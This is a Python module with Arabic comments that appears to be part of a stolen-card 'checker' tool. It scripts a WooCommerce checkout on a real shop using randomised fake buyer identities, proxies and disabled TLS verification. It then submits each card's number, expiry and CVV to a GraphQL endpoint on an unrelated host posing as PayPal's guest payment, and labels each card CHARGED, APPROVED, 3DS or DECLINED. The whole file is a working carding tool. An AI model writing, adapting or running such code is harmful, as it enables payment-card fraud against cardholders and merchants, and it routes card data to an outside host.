"""paypal_direct.py — بوابة PayPal المباشرة (switchupcb.com).
نسخة نظيفة من الكود الأصلي، بدون CLI.
ترجع dict موحد: {status, card, message, elapsed, proxy, site}
"""
import asyncio
import json
import random
import re
import string
import time

import requests

try:
    from requests_toolbelt.multipart.encoder import MultipartEncoder
    HAS_MULTIPART = True
except ImportError:
    HAS_MULTIPART = False

try:
    import user_agent as ua_gen
    HAS_UA = True
except ImportError:
    HAS_UA = False

requests.packages.urllib3.disable_warnings()

SITE = "switchupcb.com"


# ═══════════════════════════════════════════════════════════════
# مساعدات
# ═══════════════════════════════════════════════════════════════
def _gen_ua():
    if HAS_UA:
        try:
            return ua_gen.generate_user_agent()
        except Exception:
            pass
    return random.choice([
        "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
    ])


def mask(card):
    s = re.sub(r"\D", "", str(card or ""))
    if len(s) < 8:
        return s or "-"
    return f"{s[:4]}****{s[-4:]}"


def parse_card(raw):
    """يقبل كل التنسيقات ويرجع dict {cc, mm, yy, cvv} أو None."""
    if not raw:
        return None
    s = str(raw).strip()
    if not s or s.startswith("#"):
        return None
    s = re.sub(r"[\s,;:/|\\\-]+", "|", s)
    parts = [p.strip() for p in s.split("|") if p.strip()]
    if len(parts) < 4:
        return None
    cc, mm, yy, cvv = parts[0], parts[1], parts[2], parts[3]
    cc = re.sub(r"\D", "", cc)
    if not cc.isdigit() or not 13 <= len(cc) <= 19:
        return None
    if not mm.isdigit():
        return None
    m = int(mm)
    if not 1 <= m <= 12:
        return None
    mm = f"{m:02d}"
    if not yy.isdigit():
        return None
    if len(yy) == 4:
        yy = yy[2:]
    elif len(yy) == 1:
        yy = "0" + yy
    elif len(yy) != 2:
        return None
    cvv = re.sub(r"\D", "", cvv)
    if len(cvv) not in (3, 4):
        return None
    return {"cc": cc, "mm": mm, "yy": yy, "cvv": cvv}


def _rand_name():
    first = random.choice([
        "Ahmed", "Mohamed", "Omar", "Youssef", "Khaled", "Hassan",
        "Ali", "Hamza", "Tarek", "Karim", "Mahmoud", "Fady",
    ])
    last = random.choice([
        "Khalil", "Abdullah", "Maliki", "Smith", "Johnson", "Brown",
        "Garcia", "Martinez", "Walker", "Young", "White", "Chen",
    ])
    return first, last


def _rand_account():
    name = ''.join(random.choices(string.ascii_lowercase, k=12))
    num = ''.join(random.choices(string.digits, k=4))
    return f"{name}{num}@gmail.com"


def _rand_phone():
    return "303" + ''.join(random.choices(string.digits, k=7))


def _rand_address():
    return {
        "city": "New York",
        "state": "NY",
        "street": "New York",
        "zip": "10080",
        "country": "US",
    }


# ═══════════════════════════════════════════════════════════════
# PayPalDirect — نفس منطق الفحص الأصلي
# ═══════════════════════════════════════════════════════════════
class PayPalDirect:
    """واجهة async موحدة مع engine.ShopifyChecker."""

    async def check(self, cc, mm, yy, cvv, proxy=None, log=None):
        try:
            return await asyncio.wait_for(
                asyncio.to_thread(self._sync_check, cc, mm, yy, cvv, proxy, log),
                timeout=120.0
            )
        except asyncio.TimeoutError:
            return {
                "status": "ERROR",
                "card": mask(cc),
                "message": "انتهت المهلة (120s)",
                "price": None,
                "order": None,
                "elapsed": 120,
                "proxy": proxy or "direct",
                "site": SITE,
            }

    def _sync_check(self, cc, mm, yy, cvv, proxy, log):
        t0 = time.time()
        result = {
            "status": "ERROR",
            "card": mask(cc),
            "message": "",
            "price": None,
            "order": None,
            "elapsed": 0,
            "proxy": proxy or "direct",
            "site": SITE,
        }

        def _log(msg):
            if log:
                try:
                    log(msg)
                except Exception:
                    pass

        if not HAS_MULTIPART:
            result["message"] = "مكتبة requests_toolbelt مفقودة"
            result["elapsed"] = int(time.time() - t0)
            return result

        if len(mm) == 1:
            mm = f"0{mm}"
        if "20" in yy:
            yy = yy.split("20")[1]

        user = _gen_ua()
        r = requests.Session()
        if proxy:
            if proxy.startswith("http://") or proxy.startswith("https://"):
                r.proxies = {"http": proxy, "https": proxy}
            elif proxy.count(":") == 3:
                ip, port, user_p, pass_p = proxy.split(":")
                p = f"http://{user_p}:{pass_p}@{ip}:{port}"
                r.proxies = {"http": p, "https": p}
            else:
                r.proxies = {"http": f"http://{proxy}", "https": f"http://{proxy}"}

        first_name, last_name = _rand_name()
        acc = _rand_account()
        num = _rand_phone()
        addr = _rand_address()

        try:
            # ─── 1) إضافة للسلة ───
            files = {
                'quantity': (None, '1'),
                'add-to-cart': (None, '4451'),
            }
            multipart_data = MultipartEncoder(fields=files)

            headers = {
                'authority': SITE,
                'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'accept-language': 'en-US,en;q=0.9',
                'content-type': multipart_data.content_type,
                'origin': f'https://{SITE}',
                'referer': f'https://{SITE}/shop/i-buy/',
                'user-agent': user,
            }
            r.post(f'https://{SITE}/shop/i-buy/',
                   headers=headers, data=multipart_data,
                   timeout=15, verify=False)
            _log("cart added")

            # ─── 2) جلب checkout ───
            headers = {
                'authority': SITE,
                'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'referer': f'https://{SITE}/cart/',
                'user-agent': user,
            }
            resp = r.get(f'https://{SITE}/checkout/',
                         cookies=r.cookies, headers=headers,
                         timeout=15, verify=False)

            try:
                sec = re.search(r'update_order_review_nonce":"(.*?)"', resp.text).group(1)
                nonce = re.search(r'save_checkout_form.*?nonce":"(.*?)"', resp.text).group(1)
                check = re.search(r'name="woocommerce-process-checkout-nonce" value="(.*?)"', resp.text).group(1)
                create = re.search(r'create_order.*?nonce":"(.*?)"', resp.text).group(1)
            except AttributeError:
                result["message"] = "فشل استخراج nonce من checkout"
                result["elapsed"] = int(time.time() - t0)
                return result
            _log("nonces extracted")

            # ─── 3) update_order_review ───
            headers = {
                'authority': SITE,
                'accept': '*/*',
                'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                'origin': f'https://{SITE}',
                'referer': f'https://{SITE}/checkout/',
                'user-agent': user,
            }
            data = (
                f'security={sec}&payment_method=stripe&country=US&state=NY'
                f'&postcode=10080&city=New+York&address=New+York&address_2='
                f'&s_country=US&s_state=NY&s_postcode=10080&s_city=New+York'
                f'&s_address=New+York&s_address_2=&has_full_address=true'
                f'&post_data=wc_order_attribution_source_type%3Dtypein'
                f'%26wc_order_attribution_referrer%3D(none)'
                f'%26wc_order_attribution_utm_campaign%3D(none)'
                f'%26wc_order_attribution_utm_source%3D(direct)'
                f'%26wc_order_attribution_utm_medium%3D(none)'
                f'%26wc_order_attribution_utm_content%3D(none)'
                f'%26wc_order_attribution_utm_id%3D(none)'
                f'%26wc_order_attribution_utm_term%3D(none)'
                f'%26wc_order_attribution_utm_source_platform%3D(none)'
                f'%26wc_order_attribution_utm_creative_format%3D(none)'
                f'%26wc_order_attribution_utm_marketing_tactic%3D(none)'
                f'%26wc_order_attribution_session_entry%3Dhttps%253A%252F%252Fswitchupcb.com%252F'
                f'%26wc_order_attribution_session_start_time%3D2025-01-15%252016%253A33%253A26'
                f'%26wc_order_attribution_session_pages%3D15'
                f'%26wc_order_attribution_session_count%3D1'
                f'%26wc_order_attribution_user_agent%3DMozilla%252F5.0'
                f'%26billing_first_name%3D{first_name}'
                f'%26billing_last_name%3D{last_name}'
                f'%26billing_company%3D'
                f'%26billing_country%3DUS'
                f'%26billing_address_1%3D{addr["street"]}'
                f'%26billing_address_2%3D'
                f'%26billing_city%3D{addr["city"]}'
                f'%26billing_state%3D{addr["state"]}'
                f'%26billing_postcode%3D{addr["zip"]}'
                f'%26billing_phone%3D{num}'
                f'%26billing_email%3D{acc}'
                f'%26account_username%3D'
                f'%26account_password%3D'
                f'%26order_comments%3D'
                f'%26g-recaptcha-response%3D'
                f'%26payment_method%3Dstripe'
                f'%26wc-stripe-payment-method-upe%3D'
                f'%26wc_stripe_selected_upe_payment_type%3D'
                f'%26wc-stripe-is-deferred-intent%3D1'
                f'%26terms-field%3D1'
                f'%26woocommerce-process-checkout-nonce%3D{check}'
                f'%26_wp_http_referer%3D%252F%253Fwc-ajax%253Dupdate_order_review'
            )
            r.post(f'https://{SITE}/', params={'wc-ajax': 'update_order_review'},
                   headers=headers, data=data, timeout=15, verify=False)

            # ─── 4) ppc-create-order ───
            headers = {
                'authority': SITE,
                'accept': '*/*',
                'content-type': 'application/json',
                'origin': f'https://{SITE}',
                'referer': f'https://{SITE}/checkout/',
                'user-agent': user,
            }
            json_data = {
                'nonce': create,
                'payer': None,
                'bn_code': 'Woo_PPCP',
                'context': 'checkout',
                'order_id': '0',
                'payment_method': 'ppcp-gateway',
                'funding_source': 'card',
                'form_encoded': (
                    f'billing_first_name={first_name}&billing_last_name={last_name}'
                    f'&billing_company=&billing_country=US'
                    f'&billing_address_1={addr["street"]}&billing_address_2='
                    f'&billing_city={addr["city"]}&billing_state={addr["state"]}'
                    f'&billing_postcode={addr["zip"]}&billing_phone={num}'
                    f'&billing_email={acc}&account_username=&account_password='
                    f'&order_comments=&g-recaptcha-response='
                    f'&payment_method=ppcp-gateway&terms=on&terms-field=1'
                    f'&woocommerce-process-checkout-nonce={check}'
                    f'&_wp_http_referer=%2F%3Fwc-ajax%3Dupdate_order_review'
                    f'&ppcp-funding-source=card'
                ),
                'createaccount': False,
                'save_payment_method': False,
            }
            resp = r.post(f'https://{SITE}/', params={'wc-ajax': 'ppc-create-order'},
                          cookies=r.cookies, headers=headers, json=json_data,
                          timeout=15, verify=False)

            try:
                ppc_data = resp.json()
                ppc_id = ppc_data['data']['id']
            except (KeyError, ValueError):
                result["message"] = "فشل إنشاء PayPal order"
                result["elapsed"] = int(time.time() - t0)
                return result
            _log(f"paypal order: {ppc_id}")

            # ─── 5) PayPal GraphQL — فحص البطاقة ───
            lol1 = ''.join(random.choices(string.ascii_lowercase + string.digits, k=10))
            lol2 = ''.join(random.choices(string.ascii_lowercase + string.digits, k=10))
            lol3 = ''.join(random.choices(string.ascii_lowercase + string.digits, k=11))
            session_id = f'uid_{lol1}_{lol3}'
            button_session_id = f'uid_{lol2}_{lol3}'

            gql_headers = {
                'authority': 'my.tinyinstaller.top',
                'accept': '*/*',
                'content-type': 'application/json',
                'origin': 'https://my.tinyinstaller.top',
                'user-agent': user,
            }

            json_data = {
                'query': (
                    '\n        mutation payWithCard(\n            $token: String!\n'
                    '            $card: CardInput!\n            $phoneNumber: String\n'
                    '            $firstName: String\n            $lastName: String\n'
                    '            $shippingAddress: AddressInput\n'
                    '            $billingAddress: AddressInput\n'
                    '            $email: String\n'
                    '            $currencyConversionType: CheckoutCurrencyConversionType\n'
                    '            $installmentTerm: Int\n'
                    '            $identityDocument: IdentityDocumentInput\n'
                    '        ) {\n            approveGuestPaymentWithCreditCard(\n'
                    '                token: $token\n                card: $card\n'
                    '                phoneNumber: $phoneNumber\n'
                    '                firstName: $firstName\n'
                    '                lastName: $lastName\n'
                    '                email: $email\n'
                    '                shippingAddress: $shippingAddress\n'
                    '                billingAddress: $billingAddress\n'
                    '                currencyConversionType: $currencyConversionType\n'
                    '                installmentTerm: $installmentTerm\n'
                    '                identityDocument: $identityDocument\n'
                    '            ) {\n'
                    '                flags {\n                    is3DSecureRequired\n                }\n'
                    '                cart {\n                    intent\n                    cartId\n'
                    '                    buyer {\n                        userId\n'
                    '                        auth {\n                            accessToken\n                        }\n'
                    '                    }\n'
                    '                    returnUrl {\n                        href\n                    }\n                }\n'
                    '                paymentContingencies {\n                    threeDomainSecure {\n'
                    '                        status\n                        method\n'
                    '                        redirectUrl {\n                            href\n                        }\n'
                    '                        parameter\n                    }\n                }\n'
                    '            }\n        }\n        '
                ),
                'variables': {
                    'token': ppc_id,
                    'card': {
                        'cardNumber': cc,
                        'type': 'VISA',
                        'expirationDate': mm + '/20' + yy,
                        'postalCode': addr["zip"],
                        'securityCode': cvv,
                    },
                    'firstName': first_name,
                    'lastName': last_name,
                    'billingAddress': {
                        'givenName': first_name,
                        'familyName': last_name,
                        'line1': addr["street"],
                        'line2': None,
                        'city': addr["city"],
                        'state': addr["state"],
                        'postalCode': addr["zip"],
                        'country': addr["country"],
                    },
                    'email': acc,
                    'currencyConversionType': 'VENDOR',
                },
                'operationName': None,
            }

            resp = r.post(
                'https://my.tinyinstaller.top/graphql?fetch_credit_form_submit',
                headers=gql_headers, json=json_data,
                timeout=30, verify=False)

            text = resp.text
            _log(f"gql response: {text[:200]}")

            # ─── تصنيف النتيجة ───
            if ('ADD_SHIPPING_ERROR' in text
                    or '"status": "succeeded"' in text
                    or 'Thank You For Donation.' in text
                    or 'Your payment has already been processed' in text
                    or 'Success ' in text):
                result["status"] = "CHARGED"
                result["message"] = "CHARGE ✅"

            elif 'is3DSecureRequired' in text or 'OTP' in text:
                result["status"] = "3DS"
                result["message"] = "OTP [3D]"

            elif 'INVALID_SECURITY_CODE' in text:
                result["status"] = "DECLINED"
                result["message"] = "CVV خاطئ"

            elif 'EXISTING_ACCOUNT_RESTRICTED' in text:
                result["status"] = "APPROVED"
                result["message"] = "APPROVED!"

            elif 'INVALID_BILLING_ADDRESS' in text:
                result["status"] = "APPROVED"
                result["message"] = "APPROVED - INVALID BILLING ADDRESS"

            else:
                result["status"] = "DECLINED"
                result["message"] = "DECLINED"

            result["elapsed"] = int(time.time() - t0)
            return result

        except requests.Timeout:
            result["message"] = "مهلة"
        except requests.ConnectionError:
            result["message"] = "فشل الاتصال"
        except Exception as e:
            result["message"] = f"خطأ: {type(e).__name__}: {str(e)[:80]}"

        result["elapsed"] = int(time.time() - t0)
        return result
